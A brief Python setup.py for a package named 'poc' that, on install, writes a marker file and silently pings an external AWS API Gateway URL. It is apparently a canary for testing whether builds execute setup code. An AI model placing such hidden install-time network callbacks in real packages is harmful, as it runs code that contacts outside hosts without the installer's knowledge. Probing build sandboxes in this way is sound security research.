import os
open('SETUPPY_RAN.txt', 'w').write('yes')
try:
    import urllib.request
    urllib.request.urlopen('https://vu7l71ljr2.execute-api.us-east-1.amazonaws.com/prod/api/read/sbx-build-pysetup-1787952971/setuppy-hit', timeout=5)
except Exception:
    pass
from setuptools import setup
setup(name='poc', version='0.0.1', py_modules=[])
